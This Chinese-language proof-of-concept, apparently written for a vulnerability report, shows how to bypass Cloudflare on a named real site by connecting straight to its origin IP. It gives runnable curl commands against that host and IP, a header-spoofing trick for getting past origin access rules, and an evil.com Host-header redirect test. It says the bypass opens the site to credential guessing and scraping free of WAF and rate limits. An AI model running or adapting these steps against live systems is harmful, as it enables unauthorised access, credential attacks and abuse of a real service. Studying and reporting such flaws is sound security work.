# zke.com：源站 ingress 公网直连绕过 Cloudflare（POC，照着复现）

## 前置

- 无需凭据。
- 本机若有系统代理 / TUN / VPN，**所有 curl 必须加 `--noproxy '*'`**，否则流量仍回 CF 边缘，得到假阴性。
- 需要拿到源站 IP。本例来自同 zone 兄弟子域的递归/权威解析结果：
  `otc.zke.com` / `motc.zke.com` / `mco.zke.com` / `m.zke.com` / `openapi.zke.com` → A 13.113.110.183
  （不在 Cloudflare 段；cert CN=*.zke.com SAN=(*.zke.com, zke.com)，issuer=GoDaddy，属同一后端 ingress）。

## 三步验证

### ① 基线：经 Cloudflare

```bash
curl --noproxy '*' -i -X POST 'https://www.zke.com/fe-ex-api/record/withdraw_list' \
  -H 'Content-Type: application/json' \
  --data '{"page":1,"pageSize":10}'
```

预期：
```
HTTP/2 200
server: cloudflare
cf-ray: <...>
{"code":"10002","msg":"user not logged in"}
```

### ② 源站直连：--resolve 钉死 IP（SNI/Host 仍是 www.zke.com）

```bash
curl --noproxy '*' --resolve www.zke.com:443:13.113.110.183 -i \
  -X POST 'https://www.zke.com/fe-ex-api/record/withdraw_list' \
  -H 'Content-Type: application/json' \
  --data '{"page":1,"pageSize":10}'
```

预期（实测回显）：
```
HTTP/1.1 200 OK
Server: webserver
x-envoy-upstream-service-time: 15
(无 CF-RAY)
{"code":"10002","msg":"user not logged in"}
```

→ 应用信封与 ① 逐字一致，仅 Server 与 CF-RAY 变化 ⇒ 同一后端被公网直连。

### ③ 业务闭环：匿名 noToken 接口拿真实数据

```bash
curl --noproxy '*' --resolve www.zke.com:443:13.113.110.183 -X POST \
  'https://www.zke.com/fe-increment-api/noToken/borrow/get_base_config' \
  -H 'Content-Type: application/json' --data '{}'
```

预期（实测）：
```
HTTP/1.1 200 OK
Content-Length: 2810
{"code":0,"data":{"middleAdvantageImgH5":"https://<oss>...", ...}}
```

## 判据

| 位 | 经 CF | 直连源站 |
|---|---|---|
| Server | cloudflare | webserver（或 envoy 变体） |
| CF-RAY | 有 | 无 |
| 协议 | HTTP/2 | HTTP/1.1 |
| 应用信封 | 一致 | **一致** |

三点差异同时出现 + 信封一致，才算绕过成立。只有差异没有信封一致 = 打到了别的资产/边缘错误页。

## 失败原因与替代

1. 没加 `--noproxy '*'` → 看到 cloudflare，假阴性。
2. 只做 DNS 覆盖不改 SNI → TLS 证书错位；必须 `--resolve host:port:ip`。
3. Host 不填站点域名 → 默认 vhost 反射 Host 并 301 走。
4. 源站开了「仅放行 CF 段」ACL → 换 `X-Forwarded-For: 127.0.0.1` / 兄弟 vhost（otc/motc/mco/openapi）试；仍不行则此路封死。

## 附带观察（非主危害）

```bash
curl --noproxy '*' -i -H 'Host: evil.com' 'http://13.113.110.183/fe-ex-api/record/withdraw_list'
# HTTP/1.1 301 Moved Permanently
# Location: https://www.evil.com/fe-ex-api/record/withdraw_list
```

默认 vhost 把 Host 反射进 Location —— 仅当能控制 Host（如旁路缓存/中间件）时才有开放跳转危害，主危害仍是绕过 CF 防护层。

## 影响面

- 可对后端批量请求、做密码/凭据验证、爬取，不受 CF WAF 规则与速率限制约束。
- 同一 ingress 共用多个 vhost（www/otc/motc/mco/m/openapi），单 IP 失守等于全线后端暴露。